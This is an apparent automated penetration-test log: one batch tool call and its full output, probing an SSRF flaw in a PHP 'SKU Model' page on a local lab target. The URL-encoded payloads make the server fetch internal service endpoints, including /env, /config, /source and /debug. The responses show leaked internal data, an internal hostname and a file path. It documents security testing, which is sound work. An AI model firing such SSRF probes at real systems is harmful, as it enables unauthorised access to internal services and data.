# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-4
- **Identifier**: ssrf_4455_param_injection_enum
- **Call ID**: 3JWblYlVr5YhXphTg8o8TRA1XY3

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 8
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
packet: |-
    POST /sku_url.php HTTP/1.1
    Host: 127.0.0.1:8081
    User-Agent: Mozilla/5.0
    Content-Type: application/x-www-form-urlencoded
    Accept: */*

    url={{PATH}}
paths: |-
    http%3A%2F%2F127.0.0.1%3A4455%2Fsku_validation%3Fsku%3DTESTINJECT1
    http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%3Fsku%3DTRF123
    http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%3Fid%3D1
    http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fdata%3Dtest
    http%3A%2F%2F127.0.0.1%3A4455%2Fdebug
    http%3A%2F%2F127.0.0.1%3A4455%2Fconfig
    http%3A%2F%2F127.0.0.1%3A4455%2Fenv
    http%3A%2F%2F127.0.0.1%3A4455%2Fsource
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 8
[info] Concurrency: 8, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/8] http%3A%2F%2F127.0.0.1%3A4455%2Fsku_validation%3Fsku%3DTESTINJECT1 -> Status: 200, Size: 707 bytes
[info] [3/8] http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%3Fid%3D1 -> Status: 200, Size: 799 bytes
[info] [4/8] http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fdata%3Dtest -> Status: 200, Size: 627 bytes
[info] [2/8] http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%3Fsku%3DTRF123 -> Status: 200, Size: 806 bytes
[info] [7/8] http%3A%2F%2F127.0.0.1%3A4455%2Fenv -> Status: 200, Size: 776 bytes
[info] [8/8] http%3A%2F%2F127.0.0.1%3A4455%2Fsource -> Status: 200, Size: 782 bytes
[info] [6/8] http%3A%2F%2F127.0.0.1%3A4455%2Fconfig -> Status: 200, Size: 782 bytes
[info] [5/8] http%3A%2F%2F127.0.0.1%3A4455%2Fdebug -> Status: 200, Size: 780 bytes
[info] === Batch Request Summary ===
[info] Total: 8, Success: 8, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-958497793.txt
[info] === Batch HTTP Request Results ===
Total Requests: 8
Successful: 8
Filtered: 0
Errors: 0

--- Request #1 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fsku_validation%3Fsku%3DTESTINJECT1
Status: 200
Size: 707 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:05:23 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 707

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_validation?sku=TESTINJECT1" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"success","data":[{"sku":"VAL123","valid":false},{"sku":"VAL456","valid":true},{"sku":"VAL789","valid":false}]}
        </div>
    

</body>
</html>


--- Request #3 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%3Fid%3D1
Status: 200
Size: 799 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:05:23 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 799

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_transfer?id=1" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"success","data":[{"sku":"TRF123","description":"Transferred Item 1","quantity":24},{"sku":"TRF456","description":"Transferred Item 2","quantity":1},{"sku":"TRF789","description":"Transferred Item 3","quantity":20}]}
        </div>
    

</body>
</html>


--- Request #4 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fdata%3Dtest
Status: 200
Size: 627 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:05:23 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 627

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_process?data=test" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"failure","message":"No data received."}
        </div>
    

</body>
</html>


--- Request #2 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%3Fsku%3DTRF123
Status: 200
Size: 806 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:05:23 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 806

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_transfer?sku=TRF123" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"success","data":[{"sku":"TRF123","description":"Transferred Item 1","quantity":60},{"sku":"TRF456","description":"Transferred Item 2","quantity":36},{"sku":"TRF789","description":"Transferred Item 3","quantity":27}]}
        </div>
    

</body>
</html>


--- Request #7 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fenv
Status: 200
Size: 776 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:05:23 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 776

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/env): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/env" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #8 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fsource
Status: 200
Size: 782 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:05:23 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 782

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/source): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/source" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #6 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fconfig
Status: 200
Size: 782 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:05:23 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 782

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/config): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/config" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #5 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fdebug
Status: 200
Size: 780 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:05:23 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 780

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/debug): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/debug" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      http%3A%2F%2F127.0.0.1%3A4455%2Fsku_validatio...   200      707       
[info] 3      http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%...   200      799       
[info] 4      http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3...   200      627       
[info] 2      http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%...   200      806       
[info] 7      http%3A%2F%2F127.0.0.1%3A4455%2Fenv                200      776       
[info] 8      http%3A%2F%2F127.0.0.1%3A4455%2Fsource             200      782       
[info] 6      http%3A%2F%2F127.0.0.1%3A4455%2Fconfig             200      782       
[info] 5      http%3A%2F%2F127.0.0.1%3A4455%2Fdebug              200      780       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
